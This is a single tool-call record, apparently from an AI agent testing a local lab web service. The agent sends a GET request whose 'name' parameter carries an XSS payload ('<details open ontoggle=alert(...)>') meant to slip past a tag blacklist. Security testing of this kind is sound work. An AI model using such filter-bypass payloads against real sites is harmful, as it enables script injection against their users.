# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if \u003cdetails open ontoggle\u003e bypasses blacklist since it's not in confirmed blacklisted tags","directly_call_identifier":"bypass_nonblacklisted_tags_details","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cdetails open ontoggle=alert('XSS')\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32785/page"}}
```

